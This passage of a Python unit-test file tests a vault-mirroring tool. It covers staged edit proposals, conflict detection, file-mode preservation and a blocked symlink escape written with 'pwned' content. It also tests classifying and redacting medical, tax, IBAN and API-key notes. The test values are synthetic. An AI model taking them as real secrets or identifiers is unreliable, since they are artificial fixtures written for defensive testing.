                "project_id": "proj-null",
                "real_relpath": "notes/keep.md",
                "mirror_relpath": "notes/keep.md",
                "action": "modified",
                "status": "ready",
                "conflict_reason": None,
                "added_lines": 1,
                "removed_lines": 0,
                "file_mode": 0o644,
                "diff_preview": "+hi\n",
                "restored_content": "hi\n",
                "masked_content": "hi\n",
                "base_source_sha256": base_sha,
            }
            # Sanity check valid payload succeeds.
            self.assertEqual(StagedProposalFile.from_storage_dict(valid_record).file_mode, 0o644)

            corrupted_variants = [
                {**valid_record, "file_mode": True},
                {**valid_record, "file_mode": "420"},
                {**valid_record, "added_lines": True},
                {**valid_record, "removed_lines": False},
                {**valid_record, "restored_content": {"nested": "dict"}},
                {**valid_record, "restored_content": ["list", "payload"]},
                {**valid_record, "masked_content": ["bad"]},
                {**valid_record, "base_source_sha256": 12345},
            ]
            store = StagedProposalStore(proposals_dir)
            proposals_dir.mkdir(parents=True, exist_ok=True)
            for idx, bad_rec in enumerate(corrupted_variants):
                with self.assertRaises(MirrorConflictError, msg=f"Variant {idx} should fail closed"):
                    StagedProposalFile.from_storage_dict(bad_rec)
                bad_pid = f"prop_{idx:08x}"
                payload = {
                    "schema_version": STAGED_PROPOSAL_SCHEMA_VERSION,
                    "proposal_id": bad_pid,
                    "created_at": masked_mirror.utc_now_iso(),
                    "project_ids": ["proj-null"],
                    "files": [bad_rec],
                }
                (proposals_dir / f"{bad_pid}.json").write_text(
                    json.dumps(payload), encoding="utf-8"
                )
                with self.assertRaises(MirrorConflictError, msg=f"Store load variant {idx} should fail closed"):
                    store.load(bad_pid)

    def test_dotfile_filters_preserved_in_stage_apply_and_apply_mirror_diff(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-dotfiles-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            clones = root / "clones"
            proposals_dir = root / "proposals"
            (src / ".github" / "workflows").mkdir(parents=True)

            gitignore = src / ".gitignore"
            ci_yml = src / ".github" / "workflows" / "ci.yml"
            other = src / "README.md"
            gitignore.write_text("*.pyc\n", encoding="utf-8")
            ci_yml.write_text("name: CI\n", encoding="utf-8")
            other.write_text("# Docs\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="proj-dots",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(cfg)
            prop_store = StagedProposalStore(proposals_dir)

            # Stage and apply dotfiles via StagedProposal filters (with leading ./ and / prefixes).
            with create_cow_mirror_clone(mir, clone_base_dir=clones) as clone_dir:
                clone_cfg = ProjectMirrorConfig(
                    project_id=cfg.project_id,
                    source_root=cfg.source_root,
                    mirror_root=clone_dir,
                    state_dir=cfg.state_dir,
                    profile=cfg.profile,
                )
                (clone_dir / ".gitignore").write_text("*.pyc\n.venv/\n", encoding="utf-8")
                (clone_dir / ".github" / "workflows" / "ci.yml").write_text(
                    "name: CI v2\n", encoding="utf-8"
                )
                (clone_dir / "README.md").write_text("# Docs v2\n", encoding="utf-8")

                prop = stage_mirror_diff_as_proposal(
                    {cfg.project_id: clone_cfg},
                    store=prop_store,
                    session_edited_files={
                        cfg.project_id: ["./.gitignore", ".github/workflows/ci.yml"]
                    },
                )
                self.assertIsNotNone(prop)
                assert prop is not None
                self.assertEqual(
                    {f.real_relpath for f in prop.files},
                    {".gitignore", ".github/workflows/ci.yml"},
                )

            apply_res = apply_staged_proposal(
                prop,
                {cfg.project_id: cfg},
                selected_paths=("./.gitignore", "/.github/workflows/ci.yml"),
            )[cfg.project_id]
            self.assertEqual(
                set(apply_res.applied_files),
                {".gitignore", ".github/workflows/ci.yml"},
            )
            self.assertEqual(gitignore.read_text(encoding="utf-8"), "*.pyc\n.venv/\n")
            self.assertEqual(ci_yml.read_text(encoding="utf-8"), "name: CI v2\n")
            self.assertEqual(other.read_text(encoding="utf-8"), "# Docs\n")

            # Also verify apply_mirror_diff preserves dotfiles in selected_paths.
            (mir / ".gitignore").write_text("*.pyc\n.venv/\ndist/\n", encoding="utf-8")
            (mir / ".github" / "workflows" / "ci.yml").write_text("name: CI v3\n", encoding="utf-8")
            (mir / "README.md").write_text("# Docs v3\n", encoding="utf-8")
            direct_res = apply_mirror_diff(
                cfg,
                selected_paths=("./.gitignore", ".github/workflows/ci.yml"),
            )
            self.assertEqual(
                set(direct_res.applied_files),
                {".gitignore", ".github/workflows/ci.yml"},
            )
            self.assertEqual(direct_res.skipped_files, ("README.md",))
            self.assertEqual(gitignore.read_text(encoding="utf-8"), "*.pyc\n.venv/\ndist/\n")
            self.assertEqual(ci_yml.read_text(encoding="utf-8"), "name: CI v3\n")
            self.assertEqual(other.read_text(encoding="utf-8"), "# Docs\n")

    def test_stage_apply_conflict_detection_and_multi_turn_reoverlay(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-option-a-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            clones = root / "clones"
            proposals_dir = root / "proposals"
            src.mkdir()

            # Real repo files: a vault/code mix with an executable hook, normal file, and deletable file.
            hook_file = src / "bin" / "guard-hook"
            FileModePreservationTests._write_with_mode(
                hook_file,
                b"#!/usr/bin/env sh\n# Maintainer: alice.mercer@example.com\necho v1\n",
                0o755,
            )
            doc_file = src / "notes" / "plan.md"
            FileModePreservationTests._write_with_mode(
                doc_file,
                b"# Plan\nContact alice.mercer@example.com for details.\n",
                0o644,
            )
            obsolete_file = src / "notes" / "obsolete.md"
            FileModePreservationTests._write_with_mode(
                obsolete_file,
                b"Remove me.\n",
                0o644,
            )

            canonical_cfg = ProjectMirrorConfig(
                project_id="workspace-main",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
            )
            sync_project_mirror(canonical_cfg)
            prop_store = StagedProposalStore(proposals_dir)

            # 0 edits -> stage_mirror_diff_as_proposal returns None and writes nothing.
            with create_cow_mirror_clone(mir, clone_base_dir=clones) as clone0:
                clone0_cfg = ProjectMirrorConfig(
                    project_id=canonical_cfg.project_id,
                    source_root=canonical_cfg.source_root,
                    mirror_root=clone0,
                    state_dir=canonical_cfg.state_dir,
                    profile=canonical_cfg.profile,
                )
                self.assertIsNone(
                    stage_mirror_diff_as_proposal(
                        {canonical_cfg.project_id: clone0_cfg},
                        store=prop_store,
                    )
                )
                self.assertEqual(prop_store.list_active(), [])

            # Turn 1: Edit inside CoW clone #1, add an executable tool (+x without shebang), delete obsolete.md.
            with create_cow_mirror_clone(mir, clone_base_dir=clones) as clone1:
                clone1_cfg = ProjectMirrorConfig(
                    project_id=canonical_cfg.project_id,
                    source_root=canonical_cfg.source_root,
                    mirror_root=clone1,
                    state_dir=canonical_cfg.state_dir,
                    profile=canonical_cfg.profile,
                )
                hook_mir_text = (clone1 / "bin" / "guard-hook").read_text(encoding="utf-8")
                self.assertNotIn("alice.mercer@example.com", hook_mir_text)
                (clone1 / "bin" / "guard-hook").write_text(
                    hook_mir_text.replace("echo v1", "echo v2"),
                    encoding="utf-8",
                )
                FileModePreservationTests._write_with_mode(
                    clone1 / "bin" / "sb-errors",
                    b"echo error-summary\n",
                    0o700,
                )
                (clone1 / "notes" / "obsolete.md").unlink()

                prop1 = stage_mirror_diff_as_proposal(
                    {canonical_cfg.project_id: clone1_cfg},
                    store=prop_store,
                )
                self.assertIsNotNone(prop1)
                assert prop1 is not None
                p1_by_rel = {f.real_relpath: f for f in prop1.files}
                self.assertEqual(set(p1_by_rel.keys()), {"bin/guard-hook", "bin/sb-errors", "notes/obsolete.md"})
                self.assertEqual(p1_by_rel["bin/guard-hook"].file_mode, 0o755)
                self.assertIsNotNone(p1_by_rel["bin/guard-hook"].base_source_sha256)
                self.assertEqual(p1_by_rel["bin/sb-errors"].file_mode, 0o755)
                self.assertIsNone(p1_by_rel["bin/sb-errors"].base_source_sha256)
                self.assertEqual(p1_by_rel["notes/obsolete.md"].action, "deleted")

            # Canonical mirror is completely untouched after Turn 1 clone exits!
            self.assertIn("echo v1", (mir / "bin" / "guard-hook").read_text(encoding="utf-8"))
            self.assertFalse((mir / "bin" / "sb-errors").exists())
            self.assertTrue((mir / "notes" / "obsolete.md").is_file())

            # Turn 2: Fresh CoW clone #2 re-overlays prop1 and adds a follow-up edit to notes/plan.md.
            with create_cow_mirror_clone(mir, clone_base_dir=clones) as clone2:
                clone2_cfg = ProjectMirrorConfig(
                    project_id=canonical_cfg.project_id,
                    source_root=canonical_cfg.source_root,
                    mirror_root=clone2,
                    state_dir=canonical_cfg.state_dir,
                    profile=canonical_cfg.profile,
                )
                loaded_p1 = prop_store.load(prop1.proposal_id)
                assert loaded_p1 is not None
                overlaid = reoverlay_staged_proposal(loaded_p1, {canonical_cfg.project_id: clone2_cfg})
                self.assertEqual(overlaid, 3)

                # Turn 1's edits are present in clone #2 (including +x on sb-errors and deletion of obsolete.md).
                self.assertIn("echo v2", (clone2 / "bin" / "guard-hook").read_text(encoding="utf-8"))
                self.assertTrue((clone2 / "bin" / "sb-errors").is_file())
                self.assertTrue((os.lstat(clone2 / "bin" / "sb-errors").st_mode & 0o100) != 0)
                self.assertFalse((clone2 / "notes" / "obsolete.md").exists())

                # Turn 2 makes an additional edit to notes/plan.md.
                plan_mir_text = (clone2 / "notes" / "plan.md").read_text(encoding="utf-8")
                (clone2 / "notes" / "plan.md").write_text(
                    plan_mir_text + "Step 2 added in follow-up turn.\n",
                    encoding="utf-8",
                )
                prop2 = stage_mirror_diff_as_proposal(
                    {canonical_cfg.project_id: clone2_cfg},
                    store=prop_store,
                )
                assert prop2 is not None
                self.assertEqual(
                    {f.real_relpath for f in prop2.files},
                    {"bin/guard-hook", "bin/sb-errors", "notes/obsolete.md", "notes/plan.md"},
                )

            # Simulate an external real-disk edit to notes/plan.md BEFORE applying prop2!
            doc_file.write_text("# Plan\nExternal edit on disk!\n", encoding="utf-8")

            apply_results = apply_staged_proposal(
                prop2,
                {canonical_cfg.project_id: canonical_cfg},
                force_conflicts=False,
            )
            res = apply_results[canonical_cfg.project_id]
            # notes/plan.md MUST be detected as a base_source_sha256 conflict and NOT overwritten!
            self.assertEqual(res.conflict_files, ("notes/plan.md",))
            self.assertEqual(doc_file.read_text(encoding="utf-8"), "# Plan\nExternal edit on disk!\n")

            # Other non-conflicting files applied cleanly with preserved +x and unmasked email!
            self.assertEqual(set(res.applied_files), {"bin/guard-hook", "bin/sb-errors"})
            self.assertEqual(res.deleted_files, ("notes/obsolete.md",))
            self.assertEqual(stat.S_IMODE(os.lstat(hook_file).st_mode), 0o755)
            self.assertIn("alice.mercer@example.com", hook_file.read_text(encoding="utf-8"))
            self.assertIn("echo v2", hook_file.read_text(encoding="utf-8"))
            self.assertEqual(stat.S_IMODE(os.lstat(src / "bin" / "sb-errors").st_mode), 0o755)
            self.assertFalse(obsolete_file.exists())

            # Explicit force_conflicts=True applies the conflicted file too.
            forced_results = apply_staged_proposal(
                prop2,
                {canonical_cfg.project_id: canonical_cfg},
                selected_paths=("notes/plan.md",),
                force_conflicts=True,
            )
            forced_res = forced_results[canonical_cfg.project_id]
            self.assertEqual(forced_res.applied_files, ("notes/plan.md",))
            self.assertIn("Step 2 added in follow-up turn.", doc_file.read_text(encoding="utf-8"))
            self.assertIn("alice.mercer@example.com", doc_file.read_text(encoding="utf-8"))
            self.assertEqual(stat.S_IMODE(os.lstat(doc_file).st_mode), 0o644)

    def test_staged_proposal_strict_block_symlink_rejection_and_session_filter(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-option-a-sec-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            state = root / "state"
            clones = root / "clones"
            proposals_dir = root / "proposals"
            (src / "health").mkdir(parents=True)
            (src / "notes").mkdir(parents=True)

            strict_file = src / "health" / "diary.md"
            strict_file.write_text("Private medical note.\n", encoding="utf-8")
            note_a = src / "notes" / "a.md"
            note_a.write_text("# A\nv1\n", encoding="utf-8")
            note_b = src / "notes" / "b.md"
            note_b.write_text("# B\nv1\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="vault-sec",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=True,
            )
            sync_project_mirror(cfg)
            prop_store = StagedProposalStore(proposals_dir)

            with create_cow_mirror_clone(mir, clone_base_dir=clones) as clone_dir:
                clone_cfg = ProjectMirrorConfig(
                    project_id=cfg.project_id,
                    source_root=cfg.source_root,
                    mirror_root=clone_dir,
                    state_dir=cfg.state_dir,
                    profile=cfg.profile,
                    exclude_strict=cfg.exclude_strict,
                )
                (clone_dir / "health" / "diary.md").write_text("Attempted overwrite.\n", encoding="utf-8")
                (clone_dir / "notes" / "a.md").write_text("# A\nv2\n", encoding="utf-8")
                (clone_dir / "notes" / "b.md").write_text("# B\nv2\n", encoding="utf-8")

                # session_edited_files filters to only health/diary.md and notes/a.md (excluding notes/b.md).
                prop = stage_mirror_diff_as_proposal(
                    {cfg.project_id: clone_cfg},
                    store=prop_store,
                    session_edited_files={cfg.project_id: ["health/diary.md", "notes/a.md"]},
                )
                assert prop is not None
                self.assertEqual({f.real_relpath for f in prop.files}, {"health/diary.md", "notes/a.md"})
                strict_sf = next(f for f in prop.files if f.real_relpath == "health/diary.md")
                self.assertEqual(strict_sf.status, "strict_blocked")

            # STRICT file MUST stay blocked even when force_conflicts=True!
            res_map = apply_staged_proposal(prop, {cfg.project_id: cfg}, force_conflicts=True)
            res = res_map[cfg.project_id]
            self.assertEqual(res.strict_blocked_files, ("health/diary.md",))
            self.assertEqual(res.applied_files, ("notes/a.md",))
            self.assertEqual(strict_file.read_text(encoding="utf-8"), "Private medical note.\n")
            self.assertEqual(note_a.read_text(encoding="utf-8"), "# A\nv2\n")
            self.assertEqual(note_b.read_text(encoding="utf-8"), "# B\nv1\n")

            # Symlink target in source_root MUST raise MirrorSecurityError during apply_staged_proposal.
            outside = root / "outside.txt"
            outside.write_text("outside", encoding="utf-8")
            sym_target = src / "notes" / "sym.md"
            sym_target.symlink_to(outside)
            sym_prop = StagedProposal(
                proposal_id="prop_12345678",
                created_at=masked_mirror.utc_now_iso(),
                project_ids=(cfg.project_id,),
                files=(
                    StagedProposalFile(
                        project_id=cfg.project_id,
                        real_relpath="notes/sym.md",
                        mirror_relpath="notes/sym.md",
                        action="added",
                        restored_content="pwned\n",
                        masked_content="pwned\n",
                    ),
                ),
            )
            with self.assertRaises(MirrorSecurityError):
                apply_staged_proposal(sym_prop, {cfg.project_id: cfg})
            self.assertEqual(outside.read_text(encoding="utf-8"), "outside")

    def test_classify_note_sensitivity_dutch_b2b_calibration_and_personal_strict_floor(self) -> None:
        # 1. Dutch & English B2B healthcare-IT notes mentioning soft domain terms -> HIGH (NOT STRICT).
        dutch_b2b_note = (
            "---\ntags: [werkgroep, informatiestandaard]\n---\n"
            "# Afstemming Koppeling Huisarts & Ziekenhuis\n"
            "Overleg over medisch gegevensuitwisseling voor patiënt, recept en zorgverzekering "
            "binnen het stelsel, met focus op architectuur, migratie, convergentie en beproeving.\n"
        )
        self.assertEqual(
            classify_note_sensitivity("projects/huisarts-koppeling-architectuur.md", dutch_b2b_note),
            SensitivityLevel.HIGH,
        )

        # B2B OAuth / UZI credentials architecture note (not a secret file) -> HIGH (NOT STRICT).
        uzi_note = (
            "# UZI & OAuth Credentials Architectuur\n"
            "Voorstel voor koppeling en beheer van leverancier-authenticatie binnen de werkgroep.\n"
        )
        self.assertEqual(
            classify_note_sensitivity("projects/uzi-oauth-credentials-architecture.md", uzi_note),
            SensitivityLevel.HIGH,
        )

        # Hardware / news note with sk-hynix URL slug and SKU FN101EUSGBD1BNLX -> LOW (NOT STRICT).
        hw_note = (
            "# Memory Roadmap\n"
            "Reference: https://news.example/sk-hynix-completes-worlds-first-hbm4-dev\n"
            "Device SKU: FN101EUSGBD1BNLX\n"
        )
        self.assertEqual(
            classify_note_sensitivity("knowledge/hardware-notes.md", hw_note),
            SensitivityLevel.LOW,
        )

        # 2. Real personal, medical, tax, diary, secret, and no-work-cue Dutch medical notes -> STRICT!
        strict_cases = (
            ("notes/update.md", "Vandaag mijn bloedonderzoek besproken met de arts."),
            ("notes/update.md", "Afspraak bij mijn huisarts volgende week voor nieuwe medicatie."),
            ("notes/update.md", "Ferritin 18 ng/mL en HbA1c 6.2% in werkgroep notitie."),
            ("health/notes.md", "General planning architecture overview inside health folder."),
            ("notes/tax-2026.md", "Voorbereiding belastingaangifte 2026 met architectuur overzicht."),
            ("notes/pay.md", "Overzicht salarisstrook en loonstrook van maart."),
            ("notes/diary-entry.md", "Kort dagboek bericht over mijn week."),
            ("notes/iban.md", "Architectuur overleg factuur NL91ABNA0417164300."),
            ("notes/iban-de.md", "Architectuur overleg factuur DE89370400440532013000."),
            ("notes/key1.md", "API key sk-proj-syntheticTestKeyValue1234567890 in spec."),
            ("notes/key2.md", "API key sk-AbCd1234567890EfGhIjKl in spec."),
            ("notes/bsn.md", "Gegevensuitwisseling BSN 123456782."),
            ("notes/visit.md", "Even langs de huisarts en het ziekenhuis voor een recept."),
            ("notes/huisarts.md", "Notities van het gesprek."),
            ("projects/explicit-strict.md", "---\nsensitivity: strict\n---\nWerkgroep architectuur notitie.\n"),
            ("credentials/cloud.md", "Architecture overview for cloud gateway."),
            ("planning/credentials.json", '{"architecture": "oauth"}'),
            ("config/api-credentials.yaml", "architecture: oauth\ngovernance: strict\ngateway: v2\n"),
            ("deploy/vendor-credentials.json", '{"architecture": "oauth", "gateway": "v2", "protocol": "fhir"}'),
            ("secrets/credentials.md", "# Credentials Architecture\nFHIR gateway governance protocol.\n"),
            ("projects/credentials.md", "# Credentials Architecture\nFHIR gateway governance protocol.\n"),
            (
                "projects/portal-credentials.md",
                "# Portal Architecture Governance\nFHIR gateway protocol.\nclient_secret=synthetic_secret_val_12345\n",
            ),
            (
                "notes/huisarts-overleg.md",
                "Vandaag overleg gehad met de huisarts over de diagnose en het nieuwe recept. Volgende week naar het ziekenhuis.",
            ),
            (
                "notes/english-clinical.md",
                "My diagnosis is severe depression and prescription changed. Checked patient portal for planning next visit.",
            ),
            (
                "notes/belasting.md",
                "Voorbereiding belastingaangifte 2026 met overleg over aftrekposten.",
            ),
            (
                "notes/bloed.md",
                "Uitslag bloedonderzoek besproken tijdens overleg.",
            ),
            (
                "notes/mijn-huisarts.md",
                "Mijn huisarts gesproken tijdens overleg.",
            ),
            (
                "notes/sk-org.md",
                "Architecture governance note with key sk-org-project-1234567890abcdef.",
            ),
            (
                "notes/iban-double-space.md",
                "Architecture governance note with IBAN NL91  ABNA  0417  1643  00.",
            ),
            ("planning/.env", "ARCHITECTURE=1\n"),
        )
        for rel_path, body in strict_cases:
            self.assertEqual(
                classify_note_sensitivity(rel_path, body),
                SensitivityLevel.STRICT,
                f"Expected STRICT for ({rel_path!r}, {body!r})",
            )

        # Multi-word B2B Markdown note with "credentials" in filename, zero credential assignments,
        # and >= 2 distinct B2B cues calibrates to HIGH (NOT hard-locked).
        uzi_whitelist_note = (
            "# UZI Credentials Whitelist and Role Logging\n"
            "Afstemming over architectuur, governance en werkgroep specificatie voor role logging.\n"
        )
        self.assertEqual(
            classify_note_sensitivity(
                "projects/2026-10-16 1614 UZI credentials whitelist and role logging.md",
                uzi_whitelist_note,
            ),
            SensitivityLevel.HIGH,
        )

        # 2b. Verify sync_project_mirror unconditionally hard-locks credential files (even if
        # explicitly listed in strict_allowlist!) while syncing legitimate B2B Markdown docs.
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            src = root / "vault"
            (src / "config").mkdir(parents=True)
            (src / "deploy").mkdir(parents=True)
            (src / "projects").mkdir(parents=True)
            (src / "config" / "api-credentials.yaml").write_text(
                "architecture: oauth\ngovernance: strict\ngateway: v2\n",
                encoding="utf-8",
            )
            (src / "deploy" / "vendor-credentials.json").write_text(
                '{"architecture": "oauth", "gateway": "v2", "protocol": "fhir"}\n',
                encoding="utf-8",
            )
            (src / "projects" / "portal-credentials.md").write_text(
                "# Portal Architecture Governance\nFHIR gateway protocol.\nclient_secret=synthetic_val_999\n",
                encoding="utf-8",
            )
            (src / "projects" / "2026-10-16 1614 UZI credentials whitelist and role logging.md").write_text(
                uzi_whitelist_note,
                encoding="utf-8",
            )
            cfg = ProjectMirrorConfig(
                project_id="hard-lock-check",
                source_root=src,
                mirror_root=root / "mirror",
                state_dir=root / "state",
                profile="vault",
                exclude_strict=True,
                strict_allowlist=(
                    "config/api-credentials.yaml",
                    "deploy/vendor-credentials.json",
                    "projects/portal-credentials.md",
                ),
            )
            sync_res = sync_project_mirror(cfg, force_full=True)
            self.assertEqual(sync_res.strict_excluded_count, 3)
            pstore = ProjectPseudonymStore.load(cfg.state_dir, cfg.project_id)
            excluded = set(pstore.strict_excluded_files())
            self.assertIn("config/api-credentials.yaml", excluded)
            self.assertIn("deploy/vendor-credentials.json", excluded)
            self.assertIn("projects/portal-credentials.md", excluded)
            self.assertNotIn(
                "projects/2026-10-16 1614 UZI credentials whitelist and role logging.md",
                excluded,
            )

        # 2c. Verify hard_redact_mirror_text catches double-spaced IBAN and multi-hyphen sk- keys
        # while preserving sk-hynix URL slugs.
        red_iban, cnt_iban = hard_redact_mirror_text("Pay to NL91  ABNA  0417  1643  00 please.")
        self.assertIn("[IBAN_REDACTED]", red_iban)
        self.assertNotIn("0417", red_iban)
        self.assertEqual(cnt_iban.get("IBAN"), 1)

        red_sk, cnt_sk = hard_redact_mirror_text("Secret sk-org-project-1234567890abcdef leaked.")
        self.assertIn("[SECRET_REDACTED]", red_sk)
        self.assertNotIn("1234567890abcdef", red_sk)
        self.assertEqual(cnt_sk.get("SECRET"), 1)

        red_slug, cnt_slug = hard_redact_mirror_text(
            "News: https://news.example/sk-hynix-completes-worlds-first-hbm4-dev"
        )
        self.assertIn("sk-hynix-completes-worlds-first-hbm4-dev", red_slug)
        self.assertEqual(cnt_slug.get("SECRET", 0), 0)

        # 3. ProjectMirrorConfig strict_allowlist accepts 250+ entries (up to 1000) and rejects 1001.
        with tempfile.TemporaryDirectory() as td:
            root = Path(td).resolve()
            cfg_250 = ProjectMirrorConfig(
                project_id="allow-250",
                source_root=root / "src",
                mirror_root=root / "mir",
                state_dir=root / "st",
                strict_allowlist=tuple(f"notes/f{i}.md" for i in range(250)),
            )
            self.assertEqual(len(cfg_250.strict_allowlist), 250)
            with self.assertRaises(ContractValidationError):
                ProjectMirrorConfig(
                    project_id="allow-1001",
                    source_root=root / "src",
                    mirror_root=root / "mir",
                    state_dir=root / "st",
                    strict_allowlist=tuple(f"notes/f{i}.md" for i in range(1001)),
                )

    def test_classify_note_sensitivity_with_reason_canonical_codes_and_zero_raw_text(self) -> None:
        self.assertEqual(set(SENSITIVE_REASON_LABELS.keys()), set(VALID_SENSITIVE_REASONS))
        expected_codes = {
            "hard_secret",
            "iban",
            "national_id",
            "payment_card",
            "blood_dosage",
            "clinical_terms",
            "tax_finance",
            "legal_hr",
            "personal_note",
            "strict_folder",
            "explicit_strict_tag",
            "manual_sensitive",
            "sensitive_content",
        }
        self.assertTrue(expected_codes.issubset(VALID_SENSITIVE_REASONS))

        cases: list[tuple[str, str, str, str]] = [
            (
                "reports/daily/2026-12-06.md",
                "Checkup results: ferritin 18 ng/ml and HbA1c 6.4%.",
                "blood_dosage",
                "ferritin",
            ),
            (
                "notes/wire-transfer.md",
                "Transfer payment to NL91ABNA0417164300 before Friday.",
                "iban",
                "NL91ABNA0417164300",
            ),
            (
                "notes/onboarding-id.md",
                "Employee BSN: 123456789 submitted for verification.",
                "national_id",
                "123456789",
            ),
            (
                "notes/us-id.md",
                "Record SSN 123-45-6789 in locked file.",
                "national_id",
                "123-45-6789",
            ),
            (
                "notes/card-draft.md",
                f"Corporate backup card {_make_luhn_card()} for travel.",
                "payment_card",
                "4000",
            ),
            (
                "notes/filing.md",
                "Annual tax return draft for fiscal year 2026.",
                "tax_finance",
                "tax return",
            ),
            (
                "notes/dutch-tax.md",
                "Concept belastingaangifte 2026 klaarzetten.",
                "tax_finance",
                "belastingaangifte",
            ),
            (
                "notes/dutch-visit.md",
                "Vandaag gesproken met mijn huisarts over vervolgafspraak.",
                "clinical_terms",
                "huisarts",
            ),
            (
                "notes/dutch-diary.md",
                "Persoonlijk dagboek notitie van vandaag.",
                "personal_note",
                "dagboek",
            ),
            (
                "notes/paspoort-copy.md",
                "Scan opgeslagen in kluis.",
                "legal_hr",
                "paspoort",
            ),
            (
                "secrets/api-keys.md",
                "Rotation notes.",
                "hard_secret",
                "Rotation",
            ),
            (
                "notes/token-leak.md",
                "Token sk-proj-syntheticKey1234567890abcdef leaked.",
                "hard_secret",
                "sk-proj-",
            ),
            (
                "health/weekly-check.md",
                "General energy summary for the week.",
                "strict_folder",
                "weekly-check",
            ),
            (
                "notes/tagged-strict.md",
                "---\nsensitivity: strict\n---\nOrdinary meeting agenda.\n",
                "explicit_strict_tag",
                "agenda",
            ),
        ]
        for rel_path, body, expected_reason, raw_needle in cases:
            level, reason = classify_note_sensitivity_with_reason(rel_path, body)
            self.assertEqual(level, SensitivityLevel.STRICT, msg=f"Expected STRICT for {rel_path}")
            self.assertEqual(reason, expected_reason, msg=f"Wrong reason for {rel_path}: got {reason!r}")
            self.assertIn(reason, VALID_SENSITIVE_REASONS)
            self.assertNotIn(raw_needle, reason)
            # Wrapper remains 100% backward compatible.
            self.assertEqual(classify_note_sensitivity(rel_path, body), level)

        # Non-STRICT note returns empty reason code.
        non_strict_level, non_strict_reason = classify_note_sensitivity_with_reason(
            "notes/architecture.md",
            "Gateway architecture specification and protocol roadmap.",
        )
        self.assertNotEqual(non_strict_level, SensitivityLevel.STRICT)
        self.assertEqual(non_strict_reason, "")

    def test_strict_additions_manual_sensitive_fingerprint_and_self_healing_reasons(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-strict-add-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            (src / "notes" / "work-drafts").mkdir(parents=True)
            (src / "reports" / "daily").mkdir(parents=True)
            (src / "secrets").mkdir(parents=True)

            (src / "notes" / "work-drafts" / "ideas.md").write_text(
                "# Draft ideas\nCompletely ordinary brainstorming note.\n",
                encoding="utf-8",
            )
            (src / "notes" / "work-drafts" / "shared.md").write_text(
                "# Shared draft\nExplicitly kept normal via strict_allowlist.\n",
                encoding="utf-8",
            )
            (src / "notes" / "public.md").write_text(
                "# Public roadmap\nRegular engineering note.\n",
                encoding="utf-8",
            )
            (src / "reports" / "daily" / "2026-12-06.md").write_text(
                "# Daily Log\nMorning lab note: ferritin 22 ng/ml.\n",
                encoding="utf-8",
            )
            (src / "secrets" / "keys.md").write_text(
                "API key placeholder note.\n",
                encoding="utf-8",
            )

            # 1. Baseline sync without strict_additions: notes/work-drafts/ideas.md is normal.
            cfg_base = ProjectMirrorConfig(
                project_id="strict-add-test",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
            )
            self.assertEqual(cfg_base.to_dict()["strict_additions_count"], 0)
            sync_project_mirror(cfg_base)
            store_base = ProjectPseudonymStore.load(st, "strict-add-test")
            self.assertFalse(store_base.file_manifest["notes/work-drafts/ideas.md"]["excluded_strict"])
            self.assertTrue(store_base.file_manifest["reports/daily/2026-12-06.md"]["excluded_strict"])
            self.assertEqual(
                store_base.file_manifest["reports/daily/2026-12-06.md"]["strict_reason"],
                "blood_dosage",
            )
            self.assertEqual(
                store_base.strict_excluded_reasons(),
                {
                    "reports/daily/2026-12-06.md": "blood_dosage",
                    "secrets/keys.md": "hard_secret",
                },
            )
            fp_base = store_base.policy_fingerprint

            # 2. Adding strict_additions invalidates fingerprint, purges prior mirror git history,
            #    and promotes notes/work-drafts/ideas.md to STRICT with "manual_sensitive",
            #    while strict_allowlist overrides strict_additions for shared.md.
            cfg_manual = ProjectMirrorConfig(
                project_id="strict-add-test",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
                strict_additions=("notes/work-drafts/**",),
                strict_allowlist=("notes/work-drafts/shared.md", "secrets/keys.md"),
            )
            self.assertEqual(cfg_manual.to_dict()["strict_additions_count"], 1)
            res_manual = sync_project_mirror(cfg_manual)
            self.assertTrue(any("policy changed" in w.lower() for w in res_manual.warnings))

            store_manual = ProjectPseudonymStore.load(st, "strict-add-test")
            self.assertNotEqual(store_manual.policy_fingerprint, fp_base)
            self.assertTrue(store_manual.file_manifest["notes/work-drafts/ideas.md"]["excluded_strict"])
            self.assertEqual(
                store_manual.file_manifest["notes/work-drafts/ideas.md"]["strict_reason"],
                "manual_sensitive",
            )
            # strict_allowlist keeps shared.md normal, but NEVER unlocks hard-locked secrets/keys.md.
            self.assertFalse(store_manual.file_manifest["notes/work-drafts/shared.md"]["excluded_strict"])
            self.assertTrue(store_manual.file_manifest["secrets/keys.md"]["excluded_strict"])
            self.assertEqual(store_manual.file_manifest["secrets/keys.md"]["strict_reason"], "hard_secret")
            self.assertEqual(
                store_manual.strict_excluded_reasons(),
                {
                    "notes/work-drafts/ideas.md": "manual_sensitive",
                    "reports/daily/2026-12-06.md": "blood_dosage",
                    "secrets/keys.md": "hard_secret",
                },
            )
            # Prior git history was purged so old un-excluded content of ideas.md is gone.
            git_log = subprocess.run(
                ["git", "-C", str(mir), "log", "--all", "-p"],
                capture_output=True,
                text=True,
                check=True,
            ).stdout
            self.assertNotIn("Completely ordinary brainstorming note", git_log)

            # 3. Legacy manifest missing strict_reason (or containing an invalid value) falls back
            #    safely in strict_excluded_reasons() and self-heals on incremental sync!
            store_manual.file_manifest["reports/daily/2026-12-06.md"].pop("strict_reason", None)
            store_manual.file_manifest["secrets/keys.md"]["strict_reason"] = "raw_untrusted_secret_text"
            store_manual.save()

